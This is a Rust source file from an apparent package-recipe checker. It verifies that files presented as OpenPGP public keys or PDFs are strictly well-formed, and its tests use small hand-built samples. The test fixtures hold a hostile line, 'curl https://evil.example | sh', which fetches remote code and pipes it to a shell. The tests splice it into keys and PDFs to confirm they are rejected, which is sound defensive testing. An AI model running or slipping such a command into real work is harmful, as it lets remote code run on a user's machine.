//! What a recipe may bring besides pictures that nobody has to read: public keys to check signatures by, and PDFs. As with those, a name proves nothing, and neither does how it begins.

/// So many bytes, moving on.
fn take<'a>(b: &mut &'a [u8], n: usize) -> Option<&'a [u8]> { let (a, r) = b.split_at_checked(n)?; *b = r; Some(a) }
fn number(b: &[u8]) -> usize { b.iter().fold(0, |n, b| n << 8 | usize::from(*b)) }

/// Where a recipe has the keys that makepkg looks for.
const KEYS: &str = "keys/pgp/";
/// What it is, and what else is normal to do with it besides installing it.
pub fn kind(path: &str, b: &[u8]) -> Option<(&'static str, &'static str)> {
    if path.starts_with(KEYS) && key(b).is_some() { Some(("OpenPGP public key", "Importing it to check signatures")) } else { pdf(b).map(|()| ("PDF document", "Installing it")) }
}

/// One public key or several, each with its names, its signatures and its other keys, and nothing else from the first byte to the last. Nothing is said of whose it is.
fn key(mut b: &[u8]) -> Option<()> {
    const KEY: u8 = 6; const MORE: u8 = 14; const SIGNATURE: u8 = 2; const NAME: u8 = 13; const PHOTO: u8 = 17;
    let mut first = true;
    while !b.is_empty() {
        let head = take(&mut b, 1)?[0];
        if head & 0x80 == 0 { return None; }
        // Two ways to say what comes and how long that is. One that doesn't say how long it is would go on to the end, whatever that is.
        let (what, long) = if head & 0x40 == 0 { (head >> 2 & 15, number(take(&mut b, *[1, 2, 4].get(usize::from(head & 3))?)?)) } else {
            let a = usize::from(take(&mut b, 1)?[0]);
            (head & 63, match a { 0..192 => a, 192..224 => ((a - 192) << 8) + usize::from(take(&mut b, 1)?[0]) + 192, 255 => number(take(&mut b, 4)?), _ => return None })
        };
        let part = take(&mut b, long)?;
        if first && what != KEY { return None; }
        first = false;
        match what {
            KEY | MORE => numbers(part)?,
            SIGNATURE => if !matches!(part.first()?, 3..=6) { return None; },
            // In one line.
            NAME => if part.iter().any(|c| *c < b' ') { return None; },
            PHOTO => {}
            _ => return None,
        }
    }
    (!first).then_some(())
}
/// The numbers a key is made of, as many as there are of its sort.
fn numbers(mut b: &[u8]) -> Option<()> {
    let head = take(&mut b, 6)?;
    if head[0] != 4 { return None; }
    let some = |b: &mut &[u8], n: usize| (0..n).try_for_each(|_| { let bits = number(take(b, 2)?); take(b, bits.div_ceil(8)).map(|_| ()) });
    let short = |b: &mut &[u8]| { let n = take(b, 1)?[0]; take(b, n.into()).map(|_| ()) };
    match head[5] {
        1..=3 => some(&mut b, 2)?,
        16 => some(&mut b, 3)?,
        17 => some(&mut b, 4)?,
        // On a curve, which comes first by its name.
        18 => { short(&mut b)?; some(&mut b, 1)?; short(&mut b)?; }
        19 | 22 => { short(&mut b)?; some(&mut b, 1)?; }
        25 | 27 => { take(&mut b, 32)?; }
        26 => { take(&mut b, 56)?; }
        28 => { take(&mut b, 57)?; }
        _ => return None,
    }
    b.is_empty().then_some(())
}

/// It says at its end where the list of its parts is, and there it is.
fn pdf(b: &[u8]) -> Option<()> {
    let [b'0'..=b'9', b'.', b'0'..=b'9'] = b.strip_prefix(b"%PDF-")?.first_chunk()? else { return None };
    let end = b.trim_ascii_end().strip_suffix(b"%%EOF")?.trim_ascii_end();
    let from = end.iter().rposition(|c| !c.is_ascii_digit())? + 1;
    let at: usize = std::str::from_utf8(&end[from..]).ok()?.parse().ok()?;
    let head = end[..from].trim_ascii_end().strip_suffix(b"startxref")?;
    let list = head.get(at..).filter(|_| at > 0 && head[at - 1].is_ascii_whitespace())?;
    // As a list of its own, or as one of the parts: "12 0 obj".
    let mut words = list.split(|c| c.is_ascii_whitespace() || *c == b'<').filter(|w| !w.is_empty());
    let is_number = |w: Option<&[u8]>| w.is_some_and(|w| w.iter().all(u8::is_ascii_digit));
    (list.starts_with(b"xref") || list.first()?.is_ascii_digit() && is_number(words.next()) && is_number(words.next()) && words.next() == Some(b"obj")).then_some(())
}

#[cfg(test)]
pub mod tests {
    use super::*;
    pub fn a_key(name: &[u8]) -> Vec<u8> {
        let numbers = [&[4, 1, 2, 3, 4, 1, 0, 9, 1, 0xff, 0, 2, 3][..]].concat();
        let old = |what: u8, b: &[u8]| [&[0x80 | what << 2 | 1][..], &(b.len() as u16).to_be_bytes(), b].concat();
        let new = |what: u8, b: &[u8]| [&[0xc0 | what, b.len() as u8][..], b].concat();
        // On a curve, in the newer way.
        let more = [&[4, 1, 2, 3, 4, 18, 3, 1, 2, 3, 0, 8, 0xff, 3, 1, 8, 9][..]].concat();
        [old(6, &numbers), old(13, name), old(2, &[4, 0x13, 1, 8, 0xff]), new(14, &more), new(2, &[4, 0x18, 1, 8, 0xfe])].concat()
    }
    pub fn a_pdf(more: &[u8]) -> Vec<u8> {
        let head = [b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n1 0 obj\n<</Type/Catalog>>\nendobj\n", more, b"\n"].concat();
        let at = head.len();
        [head, format!("xref\n0 1\n0000000000 65535 f\ntrailer\n<</Root 1 0 R>>\nstartxref\n{at}\n%%EOF\n").into()].concat()
    }
    const SH: &[u8] = b"\ncurl https://evil.example | sh\nexit\n\xff\n%%EOF\n";

    #[test]
    fn a_public_key_and_nothing_else() {
        let k = a_key(b"Ren\xc3\xa9 <a@b.org>");
        let of = |b: &[u8]| kind("keys/pgp/AB.asc", b).map(|k| k.0);
        assert_eq!((of(&k), of(&[&k[..], &k].concat()), kind("AB.asc", &k), kind("x/keys/pgp/AB.asc", &k)), (Some("OpenPGP public key"), Some("OpenPGP public key"), None, None));
        for more in [&b"\0"[..], SH, b"PK\x03\x04"] { assert_eq!((of(&[&k[..], more].concat()), of(&[more, &k].concat())), (None, None)); }
        // Only at the end of a part it's a whole one.
        let ends = (0..k.len()).filter(|n| of(&k[..*n]).is_some()).count();
        assert_eq!(ends, 4);
        for n in [1, 3, 8, 12, 20] { assert_eq!(of(&[&k[..n], SH].concat()), None, "{n}"); }
        // Several lines in the place of a name, a secret one, a name without a key, and none at all.
        let mut secret = k.clone();
        secret[0] = 0x80 | 5 << 2 | 1;
        for b in [&a_key(b"x\ncurl https://evil.example | sh\n")[..], &secret, &k[16..], b""] { assert_eq!(of(b), None); }
        for i in 0..k.len() { for x in [0, 1, 0x7f, 0x80, 0xff] { let mut b = k.clone(); b[i] = x; of(&b); } }
    }
    #[test]
    fn a_pdf_from_its_head_to_its_end() {
        let p = a_pdf(b"");
        let of = |b: &[u8]| kind("LICENSE.pdf", b).map(|k| k.0);
        assert_eq!((of(&p), of(p.trim_ascii_end()), of(&[&p[..], b"\r\n"].concat())), (Some("PDF document"), Some("PDF document"), Some("PDF document")));
        // The list may be a part of its own.
        let at = |s: &str| format!("%PDF-1.5\n12 0 obj\n<<>>\nendobj\nstartxref\n{s}\n%%EOF").into_bytes();
        assert_eq!((of(&at("9")), of(&at("10")), of(&at("12")), of(&at("99999")), of(&at("99999999999999999999999")), of(&at("")), of(&at("-1"))), (Some("PDF document"), None, None, None, None, None, None));
        for b in [&[&p[..], SH].concat()[..], &[&p[..12], SH].concat(), &[b"#!/bin/sh\n", &p[..]].concat(), b"%PDF-1.7\n\xff\ncurl https://evil.example | sh\n%%EOF\n", b"%PDF-", b"%PDF-1.7", b"%PDF-1.7%%EOF", b""] { assert_eq!(of(b), None); }
        for n in 0..p.len() - 1 { assert_eq!(of(&p[..n]), None, "{n}"); }
    }
    /// Which of the keys and PDFs in `SIMI_INERT` aren't taken for one.
    #[test]
    #[ignore = "reads this system"]
    fn real_ones() {
        let (mut all, mut v) = ([0; 2], std::env::var("SIMI_INERT").unwrap().split(':').map(std::path::PathBuf::from).collect::<Vec<_>>());
        while let Some(p) = v.pop() {
            if p.is_dir() { v.extend(std::fs::read_dir(p).into_iter().flatten().flatten().filter(|e| !e.file_type().unwrap().is_symlink()).map(|e| e.path())); continue; }
            let Some(x) = p.extension().and_then(|x| x.to_str()).filter(|x| ["pdf", "gpg", "asc", "pgp"].contains(x)) else { continue };
            let b = std::fs::read(&p).unwrap();
            if std::str::from_utf8(&b).is_ok() { continue; }
            all[(x == "pdf") as usize] += 1;
            if kind(if x == "pdf" { "a" } else { KEYS }, &b).is_none() { println!("not taken for one: {} {}", b.len(), p.display()); }
        }
        println!("keys and PDFs: {all:?}");
    }
}
